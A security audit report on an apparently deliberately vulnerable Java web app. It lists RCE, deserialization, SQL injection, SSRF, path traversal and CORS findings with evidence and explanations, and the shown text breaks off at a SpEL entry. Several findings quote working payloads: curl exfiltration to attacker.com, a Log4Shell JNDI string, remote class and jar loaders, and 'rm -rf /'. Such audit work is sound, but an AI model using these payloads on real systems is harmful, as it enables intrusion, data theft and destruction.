
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Exposure of an RMI endpoint accepting untrusted Java deserialization (no deserialization filter)
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application exports a remote object and publishes an RMI registry on the default port 1099 with no deserialization filter configured (`java.rmi.server.RMIFilter` / JEP 290 `serialFilter` is never set) and no transport-level restrictions. Anyone who can reach port 1099 can send crafted serialized objects to the RMI registry and to the remote object endpoint. The RMI protocol deserializes this untrusted input automatically, which is the classic vector for RMI-based remote code execution (e.g., ysoserial gadget chains against the registry/JRMP endpoints, or JNDI lookup attacks from `Reference`-based exploits against vulnerable JDK/library versions on the classpath). Since `sayHello()` is a remotely invocable method on an exported object, an attacker with network access to the service can trigger deserialization of attacker-controlled payloads, leading to arbitrary code execution with the privileges of the server JVM. Impact is full remote code execution / server compromise. Mitigations would include applying a strict deserialization filter, restricting network exposure of port 1099, and upgrading to a JDK whose registry applies the built-in whitelist filter (8u121+).

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:25-31`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The user-supplied `filepath` request parameter is concatenated directly into a command string that is passed to `sh -c`. Because the shell interprets the whole string, an attacker can append arbitrary shell metacharacters, e.g. `GET /codeinject?filepath=/tmp;cat /etc/passwd` or `?filepath=/tmp$(whoami)`. The command output is returned in the HTTP response, giving an unauthenticated attacker full remote command execution with the privileges of the application server, enabling reading of source code and secrets, and pivoting into the internal network.

### [CRITICAL] OS Command Injection via attacker-controlled `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:42-48`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` request header is fully attacker-controlled and is concatenated into a `sh -c` command without any validation. An attacker sends a request to `/codeinject/host` with a header such as `Host: hacked.by;cat /etc/passwd` (or `Host: x && curl attacker.com/$(cat /etc/passwd | base64)`). The injected command runs server-side and its output is echoed back in the response, yielding unauthenticated remote code execution. This also demonstrates the general weakness of trusting any HTTP header as data for shell execution.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: arbitrary Origin reflection with credentials enabled
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
return info;
```
- **Explanation**: The endpoint reflects any attacker-supplied `Origin` header verbatim into `Access-Control-Allow-Origin` while also setting `Access-Control-Allow-Credentials: true`. Any malicious website can issue a cross-origin request (e.g., `fetch("https://victim/cors/vuln/origin", {credentials:"include"})`) from a logged-in victim's browser, and the browser will expose the response (including any cookie-authenticated data) to the attacker's JavaScript. This defeats the Same-Origin Policy for this endpoint and enables theft of authenticated, sensitive data. If the endpoint returns any user-specific information, this is a critical account-data disclosure; it should be fixed by validating the Origin against a strict allow-list before echoing it.

### [MEDIUM] CORS misconfiguration: wildcard `Access-Control-Allow-Origin` on sensitive endpoint
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
return info;
```
- **Explanation**: Setting `Access-Control-Allow-Origin: *` allows any origin to read the response. Because wildcard responses cannot be read with credentials, the direct impact here is limited to unauthenticated data exposure — but if this pattern is applied to endpoints returning non-public data, any website can exfiltrate that data via a victim's browser. Wildcard CORS should not be used for endpoints serving private information; use an explicit origin allow-list instead.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Untrusted Java native deserialization from attacker-controlled cookie leads to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie is fully attacker-controlled and Base64-decoded bytes are passed directly to a stock `ObjectInputStream.readObject()` with no class filtering or integrity check (no signature/HMAC, unlike the real Shiro rememberMe mechanism). Any unauthenticated attacker can supply a ysoserial gadget payload (e.g., Commons-Collections `InvokerTransformer` chains, as the code's own comment demonstrates) and achieve remote code execution on the server.

### [CRITICAL] Jackson `enableDefaultTyping` on user-supplied JSON enables polymorphic deserialization RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-93`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-94 (Code Injection)
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    ...
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` causes Jackson to instantiate arbitrary classes named in the JSON input (e.g., `["org.jsecurity.realm.jndi.JndiRealmFactory", {"jndiNames":"ldap://..."}]`, hinted by the comment on line 87). An unauthenticated attacker controls the `payload` request parameter, so they can trigger known Jackson polymorphic-typing gadget chains (JNDI lookup / template injection gadgets such as JndiRealmFactory, CommonsDBCP, JDK7u21, etc.) resulting in remote code execution.

### [MEDIUM] Blacklist-based deserialization filter is a bypassable defense
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76-77`
- **CWE**: CWE-694 (Improper Control of Generation of Identifier ('Property Injection'))-adjacent; more precisely CWE-502 with inadequate mitigation
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The only protection on this deserialization sink is a blacklist of known-gadget classes (`AntObjectInputStream`). Blacklist filters are inherently incomplete: any gadget class not on the list (gadgets from other libraries on the classpath, JDK-internal gadgets, new CVEs) can still be used for RCE. Deserialization of untrusted input should rely on a whitelist (allow-list) of expected types, or better, avoid native deserialization of attacker data entirely. This leaves the `/deserialize/rememberMe/security` endpoint exploitable via any non-blacklisted gadget chain.

### [LOW] Deserialization exception details disclosed in the HTTP response
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:81`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (InvalidClassException e) {
    logger.info(e.toString());
    return e.toString();
}
```
- **Explanation**: The raw exception message, including internal class names and library versions from the deserialization filter, is returned directly to the attacker. This aids reconnaissance by letting an attacker fingerprint the classpath and iterate on gadget candidates during exploitation of the blacklist bypass above.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization of attacker-controlled input leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    ...
    JSONObject ob = JSON.parseObject(params);
    return ob.get("name").toString();
}
```
- **Explanation**: The endpoint `/fastjson/deserialize` passes the raw, unauthenticated POST body directly into Fastjson's `JSON.parseObject()`. Fastjson enables `@type` autotype parsing (and, depending on the bundled version, is subject to well-known autotype bypasses such as the `TemplatesImpl` gadget shown hardcoded in this same file at line 32, `c3p0`, `JdbcRowSetImpl`/JNDI, `BasicDataSource`, etc.). An attacker simply POSTs a crafted JSON body to `/fastjson/deserialize`, e.g.:

```json
{"@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["<malicious class base64>"],"_name":"a","_tfactory":{},"_outputProperties":{}}
```

Fastjson instantiates the gadget class and invokes its getters, executing attacker-supplied bytecode via `defineClass`/`getOutputProperties`, resulting in arbitrary code execution (RCE) on the server. Alternatively, JNDI-based gadgets (`JdbcRowSetImpl` with `dataSourceName`) yield RCE through remote class loading or LDAP attacks. The developer's own `main()` at line 33 demonstrates this exact exploitation path (`JSON.parseObject(payload, Feature.SupportNonPublicField)` with a `TemplatesImpl` payload that executes `open -a Calculator`), confirming the intended attack against this parser. Impact: complete server compromise (remote code execution), potential lateral movement and data exfiltration.

Mitigation: upgrade Fastjson to a version with autotype restrictions (≥1.2.83 with safemode), enable `Feature.SafeMode`, and never parse untrusted input with autotype enabled.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (also `:92`, `:144`)
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
```java
String filePath = UPLOADED_FOLDER + fileName;
```
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `getOriginalFilename()` is fully attacker-controlled and is concatenated to `/tmp/` without any sanitization of path separators. An attacker can supply a filename such as `../../../etc/cron.d/pwn` or `../../webapps/ROOT/shell.jsp` in the multipart request, causing `Files.write()` to create or overwrite arbitrary files outside the upload directory (subject to process permissions). Impact includes overwriting critical configuration, planting executable content in web-served directories, or corrupting system files — potentially leading to remote code execution. Both `singleFileUpload` (no content validation at all) and `uploadPicture` are affected; in `uploadPicture` the traversal bypasses all three checks because the file is ultimately written to the attacker-chosen path at line 144–145.

### [HIGH] Arbitrary file deletion via attacker-controlled path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107` (also `:125`, `:136`, `:148`)
- **CWE**: CWE-22
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
File excelFile = convert(multifile);
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
```
- **Explanation**: When validation fails, `deleteFile(filePath)` is invoked with a path built from the unsanitized original filename. A request with filename `../../../home/user/important.db` (even one with an invalid suffix, so the delete branch is reached) causes the application to delete an arbitrary file writable by the process. Additionally, `deleteFile` is also called with the attacker-influenced suffix in `convert()` (`randomFilePath = UPLOADED_FOLDER + uuid + suffix`, line 178), extending the deletion primitive. This can be used for denial of service or to remove security-relevant files (e.g., logs, lock files, SSH keys) to enable follow-on attacks.

### [MEDIUM] Race condition on shared static state leads to uncontrolled temp-file lifecycle
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a static field mutated by `convert()` and later deleted at line 132. With concurrent uploads, thread A's `convert()` sets the path, thread B overwrites it, and A's `deleteFile(randomFilePath)` deletes B's temp file — or B's temporary file (containing attacker content with an attacker-chosen suffix) is left stranded in `/tmp` permanently because it is never deleted. Combined with the traversal in the suffix (line 176: suffix is taken from the raw original filename), this leaks attacker-controlled files on disk outside the intended cleanup flow and can corrupt other users' uploads.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] JWT session cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004
- **Evidence**:
```java
String token = JwtUtils.generateTokenByJavaJwt(loginUser);
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The `USER_COOKIE` cookie carries the bearer JWT that authenticates the user (it is later trusted by `/jwt/getName` to resolve the user identity). The cookie is created without `cookie.setHttpOnly(true)`, so it is readable by client-side JavaScript. Any XSS on the same origin (or an injected script from a compromised dependency) can steal the JWT and replay it for up to 24 hours (`setMaxAge(86400)`) to impersonate the victim. Adding the `HttpOnly` attribute prevents script-based exfiltration of the authentication token.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell — Remote Code Execution via Log4j JNDI lookup injection
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-502
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The user-controlled request parameter `token` is passed directly into the Log4j2 logger without any sanitization. If a vulnerable version of Log4j2 (2.0-beta9 through 2.14.1, CVE-2021-44228) is on the classpath, an attacker sends `GET /log4j?token=${jndi:ldap://attacker.com/exploit}`. Log4j performs message lookup substitution, resolving the JNDI reference and fetching the attacker-controlled LDAP/RMI endpoint, loading the returned Java class and executing its constructor/static initializer — resulting in unauthenticated pre-auth remote code execution on the server. The comment in the file ("Default: error/fatal/off", "Fix: Update log4j to lastet version") confirms the endpoint is intentionally vulnerable and that the message level (`error`) is enabled in the default configuration, making the attack reachable in the deployed configuration. Impact is full server compromise: arbitrary code execution, data exfiltration, lateral movement, and ransomware deployment.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Arbitrary file read via path traversal in `/path_traversal/vul`
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27` (sink at `:43-45`)
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory / Path Traversal)
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
private String getImgBase64(String imgFile) throws IOException {
    File f = new File(imgFile);
    if (f.exists() && !f.isDirectory()) {
        byte[] data = Files.readAllBytes(Paths.get(imgFile));
        return new String(Base64.encodeBase64(data));
    }
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File(...)` / `Files.readAllBytes(...)` with no validation, whitelisting, or canonicalization. An attacker can read any file on the server accessible to the application user, e.g.:
  - `GET /path_traversal/vul?filepath=../../../../../etc/passwd`
  - `GET /path_traversal/vul?filepath=/etc/shadow` (absolute paths are also accepted)
  - `GET /path_traversal/vul?filepath=../application.yml` to exfiltrate hardcoded DB credentials or secret keys from configuration files.

  The file content is returned base64-encoded in the HTTP response, making exfiltration trivial. This leads to full disclosure of sensitive files, including source code, credentials, and on misconfigured systems even SSH private keys, potentially culminating in remote code execution.

_Note_: The `/path_traversal/sec` endpoint delegates validation to `SecurityUtil.pathFilter`, whose implementation is not shown here, so its security cannot be confirmed from the code provided. The vulnerability above is in the fully visible `/vul` endpoint.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:20-29`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
...
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw HTTP request body and passes it directly to `runner.execute()` with no sandboxing (`QLExpressRunStrategy` restrictions are never enabled on this code path). QLExpress evaluates expressions with full access to the JVM, so any unauthenticated attacker who can reach the endpoint can execute arbitrary Java code, e.g. by POSTing the payload shown in the comment in the code itself:
```
url = 'http://attacker.com:8888/';
classLoader = new java.net.URLClassLoader([new java.net.URL(url)]);
classLoader.loadClass('Exploit').newInstance();
```
This loads and instantiates an attacker-supplied class from a remote URL, giving complete remote code execution on the server (arbitrary command execution, file read/write, etc.). The evaluation result is also returned to the client (`r.toString()`), letting the attacker exfiltrate command output directly, which makes the RCE fully interactive.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The attacker-controlled query parameter `cmd` is passed directly to `Runtime.exec()` with no validation or allowlisting. An unauthenticated request such as `GET /rce/runtime/exec?cmd=id` executes an arbitrary operating-system command in the application server's context and returns its output, giving the attacker full remote code execution and server compromise.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68-70`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: The user-supplied `cmd` parameter is passed as the command string to `/bin/sh -c`, which interprets shell metacharacters. A request like `GET /rce/ProcessBuilder?cmd=cat+/etc/passwd` (or any `;`/`&&`-chained command) executes arbitrary shell commands. Wrapping the command in an array does not prevent injection because the shell itself interprets the entire string. Impact: unauthenticated arbitrary command execution on the host.

### [CRITICAL] Remote Code Execution via Nashorn ScriptEngine loading attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-917 (also CWE-95)
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is embedded into a JavaScript `load("...")` expression that is evaluated by the Nashorn engine. Nashorn runs with full Java privileges, so a script hosted at the attacker-supplied URL can call `java.lang.Runtime.getRuntime().exec(...)` (exactly as the in-code POC comment demonstrates). Additionally, the unescaped `jsurl` allows breaking out of the string literal (e.g. `?jsurl=x");Runtime.getRuntime().exec("id`) to execute inline JS without hosting anything. Impact: unauthenticated remote code execution; the `load()` also causes the server to fetch the attacker's URL (SSRF component).

### [CRITICAL] Unsafe SnakeYAML Deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` (without `SafeConstructor`) instantiates arbitrary Java classes from YAML tags. The documented payload in the code comment (`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]`) loads a remote jar and executes its static initializer, yielding unauthenticated RCE via a single GET request to `/rce/vuln/yarm`. Note: the sibling endpoint `secYarm` (lines 116-120) using `SafeConstructor` is the fixed pattern, but the vulnerable endpoint remains exposed.

### [CRITICAL] Arbitrary Groovy Script Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:127-129`
- **CWE**: CWE-95
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The raw `content` parameter is compiled and evaluated as Groovy code with full access to the JVM. A request such as `GET /rce/groovy?content="whoami".execute().text` (as the in-code POC shows) or `?content="rm -rf /".execute()` executes arbitrary code/commands. Impact: unauthenticated remote code execution on the server.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL statement and executed with `Statement.executeQuery()`. An attacker can send `?username=' or '1'='1` to dump all rows (including password hashes returned at line 71–72), or use `UNION SELECT` / stacked queries (depending on driver config) to extract or modify arbitrary data from the MySQL database. The query results are returned directly in the HTTP response, giving the attacker full read access.

### [CRITICAL] SQL Injection despite use of PreparedStatement (no placeholder binding)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
...
ResultSet rs = st.executeQuery();
```
- **Explanation**: The user-controlled `username` parameter is concatenated into the SQL string *before* `prepareStatement()` is called, so no parameterization occurs — `PreparedStatement` provides no protection. The payload `?username=joychou' or 'a'='a` breaks out of the quoted literal and returns all users' usernames and passwords in the response, exactly as in the plain `Statement` case.

### [HIGH] MyBatis SQL injection via `${}` substitution (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: As documented in the endpoint's own comment (`select * from users where username = 'joychou' or '1'='1'`), the mapper interpolates `username` using MyBatis `${}` (string substitution) instead of `#{}` (bind parameter). The raw request parameter is embedded in the SQL, so `?username=joychou' or '1'='1` returns every user record (including password hashes) and UNION-based payloads allow arbitrary data extraction from the database.

### [HIGH] MyBatis SQL injection via `${}` substitution (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The mapper builds `select * from users where username like '%${username}%'`-style SQL (per the comment: `'%joychou' or '1'='1%'`), interpolating attacker input via `${}`. A payload such as `?username=joychou' or '1'='1` terminates the LIKE literal and injects a tautology, dumping all users including password columns; UNION/time-based payloads enable arbitrary database reads.

### [HIGH] SQL Injection in ORDER BY clause via unvalidated sort parameter
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: `ORDER BY` clauses cannot be parameterized with `#{}`, so the mapper interpolates the `sort` parameter via `${}`, producing e.g. `select * from users order by id desc-- asc` (as documented in the comment). An attacker controls arbitrary SQL appended after `ORDER BY`, enabling boolean/error-based injection to exfiltrate data (e.g., `?sort=(case when (select substr(password,1,1) from users limit 1)='a' then id else username end)`), or `INTO OUTFILE`/stacked statements where driver configuration permits. The secure variant at line 242 applies `SecurityUtil.sqlFilter()`, confirming this endpoint lacks that control.

## src/main/java/org/joychou/controller/SSRF.java

This controller exposes multiple deliberately unprotected SSRF endpoints. Each unvalidated endpoint is a distinct exploitable weakness.

### [HIGH] Full-protocol SSRF with arbitrary local file read via URLConnection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The attacker-supplied `url` parameter is passed directly to `HttpUtils.URLConnection()` with no scheme, host, or IP validation. `URLConnection` supports the `file`, `ftp`, `jar`, `netdoc` and `http(s)` protocols and follows redirects by default. An attacker can read local files (`?url=file:///etc/passwd`), scan internal services, or hit cloud metadata endpoints (`http://169.254.169.254/latest/meta-data/`). The response body is returned to the attacker, making this a fully readable (non-blind) SSRF.

### [HIGH] Unvalidated SSRF via HttpURLConnection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No `SecurityUtil` check and no SSRF hook, unlike the `/sec` variant. The attacker-controlled URL is fetched server-side with redirects followed by default, allowing requests to internal network hosts, localhost-only admin panels, or cloud metadata services, with the response returned to the attacker.

### [HIGH] SSRF and arbitrary file read via `URL.openStream()` with attacker-controlled URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
    // download
    response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

    URL u = new URL(url);
    ...
    inputStream = u.openStream(); // send request
```
- **Explanation**: The endpoint is documented as a file-download feature but performs no scheme or target validation. `new URL(url).openStream()` supports `file://`, so `GET /ssrf/openStream?url=file:///etc/passwd` streams arbitrary local files to the attacker; `http://` targets allow internal network SSRF and cloud metadata theft, with content streamed back in the response. Additionally, the `content-disposition` header value is built by string concatenation from attacker input (`downLoadImgFileName` derived from the URL), which is a header-injection risk on containers that do not sanitize header values.

### [HIGH] Unvalidated SSRF via HttpAsyncClients
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: Attacker-controlled `url` is fetched with no validation and redirects are followed by default. Enables internal network probing, access to localhost-only services, and retrieval of cloud provider instance credentials via the metadata service; the response is returned to the attacker.

### [HIGH] Unvalidated SSRF via RestTemplate
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: No scheme/host/IP validation and no SSRF hook. RestTemplate follows redirects, so even a redirect-based filter on internal IPs can be bypassed. The attacker can force the server to issue arbitrary HTTP(S) GET requests to internal targets and read the responses (non-blind SSRF).

### [HIGH] Unvalidated SSRF via Hutool HttpUtil
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: `HttpUtil.get(url)` is called directly with user input and no `SecurityUtil` validation or SSRF hook. Attackers can make the server request arbitrary URLs (internal hosts, localhost ports, metadata endpoints) and receive the response body.

### [HIGH] DNS rebinding bypass in SSRF check (TOCTOU between check and fetch)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918 / CWE-367 (TOCTOU race in enforcer)
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The SSRF check (`checkSSRFWithoutRedirect`) resolves the hostname and validates the resolved IP at time T1, but `HttpUtil.get(url)` performs a *second, independent* DNS resolution at time T2 when the actual connection is made. Explicitly setting the DNS cache TTL to 0 guarantees the second lookup re-queries DNS. An attacker controls a DNS server that alternates answers: a benign public IP on the first resolution (passing the check) and an internal/private IP (e.g., `127.0.0.1`, `169.254.169.254`, `10.0.0.x`) on the second. This bypasses the check and grants SSRF access to internal services, defeating the only protection this endpoint has.

### [MEDIUM] Check-then-use gap leaves SSRF protection disabled for other threads / residual misconfiguration
- **File**: `src/main/java/org/joychou/controller/SSRF.java:310`
- **CWE**: CWE-476-adjacent design flaw (global JVM-wide state mutation from request context) — report as CWE-918-enabling weakness
- **Evidence**:
```java
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
```
- **Explanation**: `java.security.Security.setProperty` mutates JVM-global security state from a request handler, without any authentication or authorization on the endpoint. Any unauthenticated user can permanently alter the JVM's DNS caching behavior for the whole application (until restart), weakening DNS-based defenses and caching guarantees for all code running in the same process. This is an insecure-configuration weakness reachable directly from an unauthenticated HTTP request.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution in Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The unauthenticated HTTP GET parameter `template` is passed directly as the template source to `Velocity.evaluate()`. Velocity templates are executed server-side with full reflective access to Java classes, so an attacker can inject template directives to invoke arbitrary code. The code's own comment demonstrates a working payload (`$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec(...)`) that executes an OS command, yielding unauthenticated Remote Code Execution on the server (e.g., `GET /ssti/velocity?template=#set($e="e");$e.getClass().forName("java.lang.Runtime")...`). Impact is total server compromise. The vulnerability should be fixed by never passing user input as a template (use it only as a data variable in the `VelocityContext`, or remove the endpoint).

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution (vuln1)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
